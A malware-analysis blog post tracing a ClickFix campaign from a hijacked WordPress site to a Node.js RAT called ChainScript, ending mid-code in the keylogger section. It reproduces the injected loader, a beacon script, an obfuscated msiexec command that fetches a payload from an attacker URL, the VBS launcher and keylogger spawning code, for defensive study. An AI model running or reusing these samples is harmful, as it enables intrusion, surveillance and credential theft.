---
title: "From Win+R to ChainScript (or Azure30): Tracing a ClickFix Chain and a Node.js RAT Through Three Builds"
date: 2026-12-19 00:00:00 +0000
categories: [malware, reversing]
tags: [clickfix, chainscript, nodejs, msi, etherhiding, sigma, yara]
---

## TL;DR
* A ClickFix chain that starts from a hijacked WordPress site, goes through a TDS and a localised "Checking if you are human" lure, and ends with the victim pasting an `msiexec` command into the Run dialog
* The command downloads a trojanized MSI (disguised as a Spotify installer) that installs a bundled Node.js runtime and a JavaScript backdoor: a newer build (***Saffron24***, built 25 November 2026) of the ***ChainScript*** RAT
* A second build with a Microsoft Teams lure (***Lime62***, built 3 December 2026) was served by the same hijacked site just under eight days later, with the same agent features and the same C2: only the names, the token, the lure and the delivery domain changed. A third build (***Willow***, Visual C++ Redistributable lure, created 6 December) arrived through the same chain from yet another delivery domain
* The `msiexec` switch is written with Unicode modifier letters (`-pᵃcᵏagᵉ`), which msiexec still accepts as `/package`, but which defeats detections looking for the literal switch. Lab-tested
* Compared to the August and October builds, it persists through a Run key only, has contract-based C2 discovery switched off (the C2 is hardcoded in the packed config) and adds a ***form keylogger*** that reads text fields through Windows UI Automation
* The Polygon resolver contracts behind the family are public, so their current C2 domains can be read straight from the chain. The contract of the August build and this sample's C2 have nothing in common, which fits the operators moving away from on-chain discovery
* Unit 42 published a December build (7 December) while this post was being finished: same Unicode `msiexec` trick, a Run key, `tar.exe` unpacking and C2 over HTTP/443. The builds keep changing, the behaviour barely does
* Included: IOCs, a MITRE ATT&CK mapping, seven Sigma rules (all validated, two of them tested in a lab VM) and two YARA rules


The whole chain at a glance:
```
crownherliving[.]com (hijacked WordPress site, injected loader)
  -> wuntred[.]com/H9E84s (301 redirect)
    -> adsmanagertgo[.]click/queryjs.js (obfuscated beacon script)
      -> sdfgkljdfgawtima[.]pro/change.php (beacons, then the ClickFix lure)
        -> victim pastes: msiexec -pᵃcᵏagᵉ "hxxp://checkinidadd[.]com/token" -q
          -> Saffron24-47ed01bb.msi (bundled Node.js + ChainScript agent)
            -> ws://fassstcheckd[.]com:3857 (C2)
```

## Prologue
What started as a simple follow-up on a sample from ***malware-traffic-analysis***, in which a NetSupport RAT was supposed to be dropped using ClickFix, turned interesting when the delivered payload turned out to be a newer build of ***ChainScript***, a Node.js RAT that has been around since at least August 2026. While I was finishing this post, Unit 42 published a December build of the same toolkit, so this analysis covers three builds of my own (the third only by its metadata) and compares them with the public ones.

## Related research
This family has already been covered publicly, so credit where it's due:
* ***Justice-Hammer, RES-0007*** (first observed 27 August 2026) - analysis of the ***"ComponentTask33"*** build, including its on-chain C2 discovery through a Polygon smart contract, along with Sigma/YARA/Suricata detections
* ***Blackpoint Cyber*** (21 September 2026) - named the family ***ChainScript*** and traced its C2 rotation across the blockchain
* ***ThreatHunter.ai, CVR-2026-1008-01*** (October 2026) - in-depth analysis of the ***"Azure30"*** build
* ***Unit 42, Timely Threat Intel*** (18 December 2026) - a December build of the toolkit, which they track as ***Azure30***, delivered through the same Unicode `msiexec` trick. It unpacks its files with `tar.exe` and talks to its C2 over plain HTTP on port 443
* Naming: Unit 42 and ThreatHunter.ai refer to the toolkit as "Azure30" (the October build's folder name), while Blackpoint named it ChainScript. They are the same family

Note that "ComponentTask33", "Azure30" and "Saffron24" (this sample) are randomly generated build folder names, even though "Azure30" has also been used for the whole toolkit. This post uses ***ChainScript***, the name Blackpoint gave to the family.

This post follows the chain from the hijacked site to the C2 server, with the delivery side covered in more detail than in the earlier reports. At the end, the build is compared with the previous ones.

## Initial Access
Initial Hijacked Site:
hxxps://crownherliving[.]com/

Checking the *Inspect* tab while browsing the website shows the following connections:
![Network tab of the hijacked site showing the injected data: URI script and requests to wuntred and sdfgkljdfgawtima](/assets/img/posts/chainscript-clickfix-nodejs-rat-new-build/01-hijacked-site-network-tab.png)

Which contains the following JS blob:
```
(async () => {
    window["us"] = JSON["parse"](atob("WyJhSFIwY0hNNkx5OTNkVzUwY21Wa0xtTnZiUzlJT1VVNE5ITT0iLCJhSFIwY0hNNkx5OW5ZVzVsWlhJdVkyOXRMMkpRVXpGak1RPT0iXQ==", ), )["map"]( (e) => atob(e));
    let _0x0a7c;
    const crt = (e) => {
        if (e)
            e["target"]["parentNode"]["removeChild"](e["target"]);
        let s = document["createElement"]("script");
        const r = window["us"]["shift"]();
        if (!r)
            return;
        s["src"] = r + "?ts=" + Math["floor"](new Date()["getTime"]() / (168681 ^ 168193));
        s["onerror"] = crt;
        document["body"]["appendChild"](s);
    }
    ;
    _0x0a7c = 894774 ^ 894775;
    crt();
}
)();

```

The base64 blob results into a list containing the following base64-encoded URLs:
* hxxps://wuntred[.]com/H9E84s
* hxxps://ganeer[.]com/bPS1c1


The loader is not specific to ChainScript. The one injected into the hijacked site (shown above) is the same one described in a June 2026 report by ***jay-salihov***, where it delivered a ***NetSupport RAT*** instead: the same `window["us"]` URL list, the same `crt()` failover function (`onerror = crt`) and the same XOR constants (`168681 ^ 168193` and `894774 ^ 894775`). The clipboard command there was a PowerShell `iex(irm ...)` one-liner, and the URL list was encoded with more layers of base64. So the same kit has delivered at least two different payloads, which fits the NetSupport RAT that this sample was originally expected to drop, and suggests that the ClickFix infrastructure and the payload are managed separately.

The hijacked site itself is also what started this analysis. On 16 November 2026, malware-traffic-analysis.net documented ***crownherliving[.]com*** serving the same ***wuntred[.]com/H9E84s*** loader, followed by ***adsmanagertgo[.]click/kyc2.js***, a fake CAPTCHA on ***adsmanagerast[.]pro*** and a PowerShell clipboard command that led to a NetSupport RAT. Thirteen days later, on 29 November, the same site and the same first two hops delivered the ChainScript MSI analysed here, through ***sdfgkljdfgawtima[.]pro***. So the hijacked site and the redirector stayed the same, while the script name, the TDS domain, the clipboard command and the payload changed.

## Second Stage 

### wuntred[.]com Payload
Requesting ***wuntred[.]com/H9E84s*** does not return the script directly. The Network tab shows two requests to it, both answered with a 301 redirect: `?ver=1.0`, initiated by a script tag in the page itself, and `?ts=`, initiated by the `data:` URI loader above (so the site carries two injection points). The script that is finally served (`queryjs.js`) comes from ***adsmanagertgo[.]click***, and its response is the obfuscated script shown below. So ***wuntred[.]com*** only acts as a redirector, and ***adsmanagertgo[.]click*** as the middleman between the hijacked site and the ClickFix server.

![Network tab of the hijacked site: the wuntred 301 redirects, queryjs.js served from adsmanagertgo (the response panel shows the obfuscated script) and the change.php requests to sdfgkljdfgawtima](/assets/img/posts/chainscript-clickfix-nodejs-rat-new-build/02-wuntred-redirect-chain.png)

The returned script is obfuscated with obfuscator.io (truncated):
```
function _0x416b(_0x125a4c,_0x2c45ea){var _0x4cdb80=_0x4cdb();return _0x416b=function(_0x416b4f,_0x468ee0){_0x416b4f=_0x416b4f-0x1a0;var _0x1f0508=_0x4cdb80[_0x416b4f];return _0x1f0508;},_0x416b(_0x125a4c,_0x2c45ea);}var _0x3e812c=_0x416b; ... }(document,window,_0x3e812c(0x1b8),atob('aHR0cHM6Ly9zZGZna2xqZGZnYXd0aW1hLnByby9jaGFuZ2UucGhw')));function _0x4cdb(){var _0x20c819=['__sync_load','async','style','appendChild','script', ...];...}
```

Pasting the full script to https://obf-io.deobfuscate.io/, we get the following script
```
(function (_0x395cc8, _0x239aa5, _0x30e36f, _0x4931e6, _0x53d430, _0x34a02a) {
  if (sessionStorage.getItem("__sync_load") === 'once') {
    return;
  }
  const _0x4dba87 = _0x395cc8.createElement("style");
  _0x4dba87.textContent = "@keyframes fadeIn{from{opacity:0}to{opacity:1}}body{opacity:0;animation:1s ease-in-out 1s forwards fadeIn}";
  _0x395cc8.head.appendChild(_0x4dba87);
  var _0x57b151 = _0x395cc8.createElement(_0x30e36f);
  _0x57b151.async = 0x1;
  _0x57b151.src = _0x4931e6 + "?fp=1&_=" + Date.now();
  _0x395cc8.head.appendChild(_0x57b151);
  var _0x3a585c = {
    'host': _0x395cc8.location.host,
    'now': Date.now()
  };
  _0x34a02a = _0x395cc8.createElement(_0x30e36f);
  _0x53d430 = _0x395cc8.getElementsByTagName(_0x30e36f)[0x0];
  _0x34a02a.async = 0x1;
  _0x34a02a.src = _0x4931e6 + "?data=" + encodeURIComponent(JSON.stringify(_0x3a585c));
  _0x53d430.parentNode.insertBefore(_0x34a02a, _0x53d430);
})(document, window, "script", atob('aHR0cHM6Ly9zZGZna2xqZGZnYXd0aW1hLnByby9jaGFuZ2UucGhw'));
```

Containing the URL: 
* hxxps://sdfgkljdfgawtima[.]pro/change.php

This script acts as a **victim beacon**. Breaking it down:
- **One-shot guard**: checks `sessionStorage` for `__sync_load === 'once'` — if already executed this session, exits immediately, preventing double-execution and limiting sandbox replay
- **Page cloaking**: injects a CSS fade-in animation (`body{opacity:0}` → fades in after 1s delay), hiding the page while scripts load silently in the background
- **Two beacons to `sdfgkljdfgawtima.pro/change.php`**:
  - Fingerprint ping: `?fp=1&_=<timestamp>` — signals a fresh victim hit, cache-busted with timestamp
  - Victim data exfil: `?data={"host":"<hijacked site domain>","now":<timestamp>}` — reports which compromised site sent the victim and when
- No response is read from either request — the script fires and exits. `change.php` is purely a one-way telemetry endpoint, likely used to track campaign reach across multiple hijacked domains

The following requests were captured in the Network tab, filtered on the domain. Both beacons are sent twice (once per load of the loader) and carry the hostname of the hijacked site:

![Network tab filtered on sdf, showing the fp and data beacon requests to sdfgkljdfgawtima that carry the hostname of the hijacked site](/assets/img/posts/chainscript-clickfix-nodejs-rat-new-build/03-change-php-beacons.png)

### ganeer[.]com Payload
At the time of the analysis, requesting the URL or just the domain returned a 404 page with the message ***not found***


### sdfgkljdfgawtima[.]pro Payload
This appears to be the "brains" of the infection, as it is the domain that will eventually serve the ClickFix payload.

The following javascript is returned from the endpoint
```

;(function(w, d) {
    fetch("https://sdfgkljdfgawtima.pro/change.php?page=")
        .then(function(r) { return r.text(); })
        .then(function(html) {
          w.setTimeout(function() {
            d.open();
            d.write(html);
            d.close();

            w.setTimeout(function() {
                var elements = d.querySelectorAll(".sync_event_click");
                for (var i = 0; i < elements.length; i++) {
                    (function(el) {
                        el.addEventListener("click", function() {
                            var data = {host: w.location.hostname, now: Date.now()};
                            var url = "https://sdfgkljdfgawtima.pro/change.php?click=1&data=" + encodeURIComponent(JSON.stringify(data));
                            if (w.navigator.sendBeacon) {
                                w.navigator.sendBeacon(url);
                            } else {
                                var img = new Image();
                                img.src = url;
                            }
                            try {
                                sessionStorage.setItem("__sync_load", "auto");
                                
                                var loadNum = parseInt(sessionStorage.getItem("__sync_load_num"));
                                if (isNaN(loadNum)) loadNum = 4;
                                loadNum--;
                                sessionStorage.setItem("__sync_load_num", loadNum);
                                if (loadNum <= 0) sessionStorage.setItem("__sync_load", "once");
                                
                            } catch(e) {}
                        });
                    })(elements[i]);
                }
            }, 100);
            if(typeof __syncBotVerify==="function"){
                __syncBotVerify("9ac040e6-d3f3-4be1-9ae0-46497ad0811a","9578fb97a0953d0acd3589cdf027641f","https://sdfgkljdfgawtima.pro/change.php");
            }
            var hp=document.createElement("a");
            hp.href="https://sdfgkljdfgawtima.pro/change.php?honeypot=1";
            hp.style.cssText="position:absolute;left:-9999px;top:-9999px;opacity:0;pointer-events:none;width:1px;height:1px;overflow:hidden";
            hp.textContent="click";
            d.body.appendChild(hp);
          }, 10000);
        })
        .catch(function() {});
})(window, document);
```



## The ClickFix Lure

![ClickFix lure page (Ctrl + V and Enter steps) above the browser Network tab, which shows the 4.28 MB change.php?page= response](/assets/img/posts/chainscript-clickfix-nodejs-rat-new-build/04-clickfix-lure-and-requests.png)

### Lure page delivery
The response of `https://sdfgkljdfgawtima.pro/change.php?page=` (~4.28 MB) is a single script that writes a base64-encoded HTML document into the page:
```
<script>document.write(decodeURIComponent(escape(atob('PCFkb2N0eXBlIGh0bWw+...'))))</script>
```

Decoding the blob gives the full lure page, titled *"Checking if you are human"*. It is a bundled React 18.3.1 application (`reconcilerVersion: "18.3.1-next-f1338f8080-20240426"`). Its own code is protected with obfuscator.io-style string arrays (e.g. `Jc`, `Nc`, `Fc`) that are rotated at load time until a checksum matches. For the main array `Jc`, replaying the rotation (59 shifts until the checksum equals `659481`) resolves the obfuscated lookups `CA(n)` to their real values.

Notable characteristics of the lure:
- **Localised social engineering**: the verification text is translated into 13 languages (en, de, fr, es, zh, ja, pt, nl, tr, ko, it, ar, hi), and the language is picked from `navigator.languages`. The page presents itself as a *"One-Time Device Verification"* with a *"Hardware Fingerprint"* and a *"90-Day Access Token"*, and its FAQ claims that *"All verification is done locally on your device"*.
- **Favicon spoofing**: the page sets its favicon to the hijacked site's own, via `https://www.google.com/s2/favicons?domain=<hostname>&sz=64`. When it runs on `localhost`/`127.0.0.1`/`0.0.0.0`/`192.168.*`/`file:`, it uses a hardcoded orange "L" SVG instead, which looks like a leftover from development.
- **OS detection**: `TE()`/`NE()` sort the visitor into `windows`, `macos`, `linux` or `mobile` based on `userAgent`, `navigator.platform`, `oscpu`, `userAgentData.platform` and `maxTouchPoints`.
- **Artifact**: the accessibility label of the key-combination component joins the keys with `" плюс "` (Russian for "plus"). This is a weak indicator only; kits are commonly resold and reused.

### Clipboard payload
The string table contains two base64 strings, which resolve as follows:

| Variable | Resolved lookup | Used for | Decoded value |
|---|---|---|---|
| `Ai` | `CA(201)` | `windows` (also the default) | `MsIeXEC -pᵃcᵏagᵉ  "http://checkinidadd.com/token" -q` |
| `HE` | `CA(192)` | `macos` | `powershell -w h -nop -` |

```
const HE=CA(192),Ai=CA(201),ni=2,mE=250,DE=1e3,QE=!0;
function zi(){const x=CA;let s=Ai;switch(yE){case x(323):{s=Ai;break}case x(292):{s=HE;break}}YE(IE(s))}
```

- `IE()` base64-decodes the selected command (`atob` → `Uint8Array` → `TextDecoder("utf-8")`).
- `YE()` copies it using `navigator.clipboard.writeText`. If that fails, `ei()` falls back to a hidden `<textarea>` plus `document.execCommand("copy")`.
- The Windows command evades simple string matching: `msiexec` is written in mixed case, and the `/package` switch is written as `-pᵃcᵏagᵉ` using Unicode modifier letters (U+1D43 `ᵃ`, U+1D4F `ᵏ`, U+1D49 `ᵉ`). As a result, detections that look for the literal `msiexec /package` will not match.
- Lab test: in a lab VM (pasted through Win + R, just like a victim would), msiexec still accepts `-pᵃcᵏagᵉ` as the `/package` switch: instead of its usage/help window, which it shows for unknown options, it tries to open the package. Both the RunMRU entry and the Sysmon process creation event keep the command line exactly as pasted (mixed case and modifier letters included), while the `Image` field is normalised to `C:\Windows\System32\msiexec.exe`.
- The macOS branch (`powershell -w h -nop -`) would not work on a stock macOS host. It looks like a placeholder or a misconfiguration in the kit.

### Victim flow
1. The "I'm not a robot" checkbox deliberately fails on the first click, showing a spinner and asking the victim to retry. The clipboard payload is written on the **second** click (`ni = 2`).
2. Step 1 asks for **Win + R**. The page does not detect the key press itself. Instead, `Mi()` listens for the browser window's `blur` event: opening the Run dialog moves focus away from the browser, and after 1 s (`DE = 1e3`) the page advances to the next step.
3. Steps 2–3 ask for **Ctrl + V** and **Enter**, which pastes and runs the `msiexec` command from the clipboard.
4. Clicking "Verify" increments the `localStorage` counter `cls` and reloads the page. Once `cls >= 2`, the lure no longer renders in that browser.


Once pasted and executed, the clipboard command downloads the remote MSI and installs it silently using msiexec:
```
MsIeXEC -pᵃcᵏagᵉ  "http://checkinidadd.com/token" -q
```

The downloaded file is ***Saffron24-47ed01bb.msi***.

## The MSI: Saffron24-47ed01bb.msi

| Field | Value |
| --- | --- |
| Filename | Saffron24-47ed01bb.msi |
| SHA256 | 51ed1609fe0127e34c163176f13aff3daece3690a3837db01a02623dc2b80876 |
| VirusTotal | https://www.virustotal.com/gui/file/51ed1609fe0127e34c163176f13aff3daece3690a3837db01a02623dc2b80876/detection |

Using the tool ***lessmsi***, we can see the following summary for the file:
![lessmsi summary of Saffron24-47ed01bb.msi: Spotify music streaming client installer by Spotify AB, created 25 November 2026](/assets/img/posts/chainscript-clickfix-nodejs-rat-new-build/05-lessmsi-summary.png)

Furthermore, the MSI file appears to contain:
* a lot of Node.js components
* a ***CrimsonPixel.vbs*** file, containing the following script:

```vbscript
Set fso = CreateObject("Scripting.FileSystemObject")
Set sh = CreateObject("WScript.Shell")
anchor = fso.GetParentFolderName(WScript.ScriptFullName)
node = fso.BuildPath(anchor, "node.exe")
launchJs = fso.BuildPath(anchor, "launch.js")
If Not fso.FileExists(node) Or Not fso.FileExists(launchJs) Then WScript.Quit 1
anchorKey = LCase(anchor)
On Error Resume Next
Set wmi = GetObject("winmgmts:\\.\root\cimv2")
Set procs = wmi.ExecQuery("SELECT CommandLine FROM Win32_Process WHERE Name = 'node.exe'")
For Each p In procs
  cl = ""
  If Not IsNull(p.CommandLine) Then cl = LCase(p.CommandLine)
  If Len(cl) > 0 And InStr(cl, anchorKey) > 0 Then WScript.Quit 0
Next
On Error GoTo 0
sh.Environment("PROCESS")("AGENT_ANCHOR") = anchor
sh.Environment("PROCESS")("AGENT_RUNTIME") = anchor
sh.Environment("PROCESS")("AGENT_APP") = anchor
sh.Environment("PROCESS")("AGENT_CONFIG") = anchor
sh.Environment("PROCESS")("AGENT_TOOLS") = anchor
sh.Run """" & node & """ """ & launchJs & """ --task", 0, False
```

* a ***launch.js*** file, which reads ***install-meta.json***, sets the `AGENT_*` environment variables to the install folder, and forwards execution to the entry script (`app\src\<entryScript>`) depending on the argument it was run with:

```javascript
const entry = meta.entryScript || 'index.js';
const nodeExe = path.join(anchor, 'node.exe');
const script = path.join(anchor, 'app', 'src', entry);
...
const argv = process.argv.slice(2);
if (argv.includes('--uninstall')) {
  forwardToEntry(['--uninstall'], { detached: false });
}
if (argv.includes('--setup')) {
  const forward = ['--setup'];
  if (argv.includes('--start')) forward.push('--start');
  forwardToEntry(forward, { detached: false });
  return;
}
if (argv.includes('--task')) {
  forwardToEntry([], { detached: true });
  return;
}
if (argv.includes('--run-wrapper')) {
  forwardToEntry(['--run-wrapper'], { detached: false });
  return;
}
...
```

With `--task` (which is how ***CrimsonPixel.vbs*** runs it), the entry script is spawned hidden (`windowsHide: true`) and detached, so ***launch.js*** exits right away and the agent keeps running in the background.

* an ***install-meta.json*** file, containing:

```json
{
  "folderName": "Saffron24",
  "taskName": "Saffron24Cast",
  "appName": "Saffron24",
  "launcherType": "vbs",
  "entryScript": "BirchVermilion.js",
  "configStore": "DawnMauveIndigo.dat",
  "launcherVbs": "CrimsonPixel.vbs",
  "buildSeed": "f5a13e5bef",
  "autostart": true,
  "autostartVersion": 10
}
```
* ***DawnMauveIndigo.dat***, containing:
```
HRcVXlgAW0BfRARTAwgKXAJbUFNQA1UAVwMNAQZTUwQAUgFRDAAHUwBWQx0RDVADFxIEUABFegtBBxcQB1ksQhFfAlBVVlYFTRNVDEcRESUJWw9UUBFxBwkHH3gSEwlTBVJVVkoXE1RQClsMAAUScQRdUhx4EUdcXwVRAQNVGUAXAwVaD19WBkEgBAUNWgdXfgRNLxZEXAxRAQNVBU5HFRJUDVRkBEEBDQIJUixCEV8EUldWVgVRHREXUAUMFRJQE3BQDmELCAMJQBV8QEcPUVVWVgVNE0ARVA4AMQdBAllXClIrCxIDRxdQXyhGQF9QVgVRAR9HRQMLAwpgE10RXxcVFlxJGgdQQBZGFgYOA1YKVR0GWg9fVV4AVhMfR0cHFQkUQSJdWgBbFiwWRA8VQ0YASA==
```
* ***agent-version.json***, containing:

```json
{
  "agentVersion": 2,
  "shellV2": true,
  "builtAt": 1795618506790,
  "features": [
    "interactive-shell",
    "manual-screenshot",
    "capabilities",
    "bundled-deps",
    "build-polymorph",
    "packed-config",
    "stale-watchdog",
    "register-ack",
    "zombie-reconnect",
    "wallet-scan-manual",
    "contract-discovery"
  ]
}
```

![Files extracted from the MSI: app and node_modules folders, the launcher files and node.exe](/assets/img/posts/chainscript-clickfix-nodejs-rat-new-build/06-msi-extracted-files.png)

The ***DawnMauveIndigo.dat*** file is the "packed-config" mentioned in ***agent-version.json***. It is simply base64 encoded and XOR'd with the ***buildSeed*** value found in ***install-meta.json*** (`f5a13e5bef`). Decoding it gives us the configuration of the agent:
```
{
  "token": "bfb99979556641df8cc551ac249bb5fc",
  "heartbeatIntervalMs": 720000,
  "firstConnectDelayMs": 60000,
  "reconnectDelayMs": 900000,
  "reconnectBackoffMaxMs": 900000,
  "staleWatchdogMs": 1020000,
  "registerAckTimeoutMs": 30000,
  "staleWatchdogIntervalMs": 60000,
  "panelUrl": "ws://fassstcheckd[.]com:3857",
  "reportClientIp": true
}
```
Which gives us the C2 panel ***ws://fassstcheckd[.]com:3857***, along with the timing settings of the agent (heartbeat every 12 minutes, 60 seconds delay before the first connection, etc).

## The Agent
The MSI installs a bundled Node.js runtime and the ChainScript agent. Every module has a random name that changes with each build, so the modules below are named after their role. They are covered in the order the agent uses them: bootstrap and C2 communication, the command dispatcher, the form keylogger and, finally, persistence. How the C2 address can be resolved through a smart contract has its own section after them.

### BirchVermilion.js
As seen in ***install-meta.json***, the entry script of the agent is ***BirchVermilion.js*** (located under `app\src\`), which ***launch.js*** spawns hidden and detached when run with the `--task` argument.

Like the second-stage script of wuntred[.]com, the script is obfuscated with obfuscator.io (as is ***MintCanyon.js***). After deobfuscating it, only the `_0x` variable names and hex numbers remain, while the names of the imported functions are kept intact. So even though every module has a random name (the "build-polymorph" feature), the imports at the top of the script tell us what each module does:
* ***ChartreuseSaffron.js*** - `loadConfig`, `getAgentInfo` (loads the config and fingerprints the host)
* ***BerylAmberTopaz.js*** - `fetchPublicIp`
* ***ForestQuartz.js*** - `handleCommand` (the command dispatcher)
* ***handlers/BirchCedar.js*** - `stopFormKeylogger`, `setFlushCallback` (form keylogger)
* ***BirchBeryl.js*** - `ensureAutostart`, `uninstallAutoStart`, `runWrapperInstallerAfterMsiExit` (persistence)
* ***DuskOrchid.js*** - `loadRemoteScript`, `runHook` (loads additional scripts from the C2)
* ***TealCedar.js*** - `waitForDeps`, `schedulePtyInstall`
* ***BronzeBeryl.js*** - `waitBeforeFirstConnect` (the 60 seconds delay from the config)
* ***MintCanyon.js*** - `resolvePanelUrl`, `startContractPolling` (C2 resolution, see below)
* ***TundraMaple.js*** - `getConnectCandidates`, `waitForWebSocketOpen`
* ***TealFuchsia.js*** - `acquireSingleInstance`
* ***handlers/PrismSalmonMint.js*** - `ShellSessionManager` (interactive shell)

```
const {
  loadConfig,
  getAgentInfo
} = require("./ChartreuseSaffron");
const {
  handleCommand,
  setReconnectFn
} = require("./ForestQuartz");
const {
  loadRemoteScript,
  runHook
} = require("./DuskOrchid");
const {
  resolvePanelUrl,
  clearPanelUrlCache,
  setOnContractUrlResolved,
  startContractPolling,
  stopContractPolling,
  getCachedContractPanelUrl,
  markContractPanelUrlHealthy,
  markContractPanelUrlUnavailable
} = require("./MintCanyon");
...
```

The script accepts the same arguments as ***launch.js*** (`--uninstall`, `--setup`, `--run-wrapper`). When run without any of them, it calls `bootstrap()`, which:
1. Acquires a single instance lock on the install folder (retrying once after 5 seconds, and exiting if another instance is already running)
2. Ensures the autostart (persistence) is installed
3. Waits for its dependencies and then for the ***firstConnectDelayMs*** (60 seconds) before connecting to the C2
4. Starts the agent and schedules the installation of the pty module (used for the interactive shell)

If anything fails during this process, `bootstrap()` is retried every 60 seconds.

#### C2 communication
The agent communicates with the panel over a WebSocket, sending JSON messages. During the handshake, the token from the config is sent in the ***X-Agent-Token*** header:
```
_0x387012 = new WebSocket(_0x4c3a61, {
  'headers': {
    'X-Agent-Token': String(config.token || '').trim()
  },
  'handshakeTimeout': _0x3c11dc
});
```

Once connected, the agent registers itself to the panel, sending its fingerprint (`getAgentInfo()`), the panel URL, its public IP (since ***reportClientIp*** is enabled) and the token. Right after that, it calls `loadRemoteScript()` with the panel URL and the token, meaning that the operator can push additional JavaScript to the agent on every connection.

The fingerprint comes from ***ChartreuseSaffron.js*** (`getAgentInfo()`), and it contains:
* A stable agent ID: the hostname, followed by the first 12 characters of the Windows ***MachineGuid***. It is also saved to ***agent-id.txt*** next to the config file
* Hostname, username, platform, architecture, uptime, total/free memory, CPU count and the first non-internal IPv4 address
* Whether the host is domain-joined, and its AD domain or workgroup name
* `shellV2: true` and `agentVersion: 2`

Two PowerShell commands are spawned by ***node.exe*** to collect part of this, which is a good detection point for the agent's startup:
```
powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "(Get-ItemProperty \"HKLM:\SOFTWARE\Microsoft\Cryptography\" -Name MachineGuid).MachineGuid"
powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "$cs = Get-CimInstance Win32_ComputerSystem; ..."
```
The domain information is particularly useful for the operator, as it tells them right away whether the victim is a home machine or part of a corporate network.

The following message types are sent by the agent:
* ***register*** - agent info and token
* ***heartbeat*** - agent info and timestamp (every 12 minutes)
* ***pong*** - reply to the panel's ping
* ***command_result*** - the result of an executed command
* ***wallet_report*** - wallet tags, wallets found and scan time
* ***av_report*** - installed security products and "sensitive" processes (after an ***av_scan*** command)
* ***keylog_batch*** - captured keylogger events

And the following are handled from the panel:
* ***ping*** - answered with a pong
* ***register_ack*** - if it contains `keyloggerEnabled: true`, the form keylogger is started automatically, otherwise it is stopped
* ***heartbeat_ack***
* ***shell*** - forwarded to the interactive shell session manager
* ***command*** - forwarded to `handleCommand()` (see `ForestQuartz.js` below)

The agent is also quite persistent in keeping the connection alive. If no ***register_ack*** is received within 30 seconds, or if the panel has been silent for 17 minutes (stale watchdog), it forces a reconnect. Failed connections are retried every 60 seconds for the first 6 attempts, and every 15 minutes after that.

How the panel URL is resolved, including the smart contract that can provide it, is covered in the **On-chain C2 Discovery** section below.

### ForestQuartz.js
***ForestQuartz.js*** is the command dispatcher of the agent (`handleCommand()`), so it contains the full list of commands the operator can send. It is also obfuscated with obfuscator.io, but this time with two string decoders: the same swapped-case base64 as ***MintCanyon.js***, and an additional RC4 layer using a different key for each string (e.g. `b(309, '@^Nw')`). Once again, the deobfuscated code is enough, as all the command names are kept intact.

Commands are received as `{type, payload, requestId}`, and the result is sent back as `{requestId, success, result}` (or `error` if the command fails). Each command is forwarded to a separate handler module:

| Command | Payload | Handler | Purpose |
|---|---|---|---|
| ***powershell*** | `command`, `timeoutMs` | ***handlers/LagoonRoseMauve.js*** | Runs a PowerShell command |
| ***cmd*** | `command`, `timeoutMs` | ***handlers/SolarTopazRuby.js*** | Runs a cmd.exe command |
| ***eval*** | `code`, `timeoutMs` | ***handlers/SalmonPearlOcean.js*** | Runs arbitrary JavaScript inside the agent |
| ***download_run*** | `url`, `args` | ***handlers/PlumZirconSilver.js*** | Downloads and runs a file |
| ***deploy*** | whole payload | ***handlers/PlumSalmon.js*** | Deploys MSI, PowerShell or CMD payloads (per Blackpoint) |
| ***files*** | whole payload | ***handlers/MeadowDenimOcean.js*** | File manager: drives, listing, read, transfer, write, delete (per Blackpoint) |
| ***screenshot*** | - | ***handlers/MintOlivePrism.js*** | Takes a screenshot ("manual-screenshot" feature) |
| ***load_script*** | - | - | Does nothing, returns *"Use panel reconnect to reload script"* |
| ***reconnect*** | - | `forceReconnectNow()` | Forces a reconnect to the panel |
| ***kill*** | - | ***BirchBeryl.js*** | Removes persistence and deletes the install folders via `%TEMP%\wa-kill-*.cmd` (see BirchBeryl.js)|
| ***wallet_scan*** | - | ***LunarCobaltUmber.js*** | Scans for crypto wallets (sent back as ***wallet_report***) |
| ***av_scan*** | - | ***handlers/SummitWillow.js*** | Enumerates security products (sent back as ***av_report***) |
| ***agent_update*** | whole payload | ***handlers/NovaSilver.js*** | Updates the agent |
| ***capabilities*** | - | hardcoded | Returns `{shellV2: true, agentVersion: 2, interactiveShell: true, formKeylogger: true}` |
| ***form_keylogger_start/stop/status*** | - | ***handlers/BirchCedar.js*** | Controls the form keylogger |

The interactive shell is not part of the dispatcher, as ***shell*** messages are handled directly by ***handlers/PrismSalmonMint.js*** (see the C2 communication part above).

The most interesting part, however, is what happens before the built-in commands are checked:
```
const i = getRemoteScript();
if (i?.["extraCommands"]?.[f]) {
  const k = await i.extraCommands[f](g);
  return {
    'requestId': h,
    'success': true,
    'result': k
  };
}
```
The remote script loaded from the panel on every connection (***DuskOrchid.js***) can register its own ***extraCommands***, and since these are checked first, it can both add new commands and override the built-in ones. Combined with the ***eval***, ***download_run*** and ***agent_update*** commands, this means that the operator can completely change the behaviour of the agent without delivering a new MSI, so the commands above are only its initial capabilities.

### BirchCedar.js
This file contains the "form keylogger" functionality. Despite its name, it does not capture keystrokes. Instead, it reads the contents of text fields through Windows UI Automation. When started, the JavaScript module writes an embedded PowerShell script to `%TEMP%\wra-form-keylogger-<epoch_ms>.ps1` and executes it in a hidden window:
```
const d = path.join(os.tmpdir(), "wra-form-keylogger-" + Date.now() + ".ps1");
  fs.writeFileSync(d, PS_SCRIPT, "utf8");
  child = spawn("powershell.exe", ["-NoProfile", "-Sta", "-ExecutionPolicy", "Bypass", "-File", d], {
    'windowsHide': true,
    'stdio': ["ignore", "pipe", 'pipe']
  });
```

A few things worth noting here:
* The `-Sta` argument is required for UI Automation to work properly, and it is not commonly seen in PowerShell command lines, which makes it a useful detection point.
* The `.ps1` file is never deleted, so every time the operator starts the keylogger, a new `wra-form-keylogger-*.ps1` file is left behind in `%TEMP%`.
* The keylogger only runs on Windows (otherwise it returns *"Windows only"*).

The PowerShell script runs in an endless loop, and every 350 milliseconds it:
1. Gets the foreground window (`GetForegroundWindow()`) and the currently focused element
2. Collects all of their `Edit`, `Document` and `ComboBox` controls
3. Reads the text of each control through UI Automation (`ValuePattern` or `TextPattern`)

For each field, the following information is captured:
```
$key = "$pid|$automationId|$fieldName|$windowTitle|$controlType"
  $prev = $last[$key]
  if ($prev -eq $value) { return }
  $last[$key] = $value

  $obj = [ordered]@{
    ts = [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
    source = Get-Source $procName
    processName = $procName
    windowTitle = $windowTitle
    fieldName = $fieldName
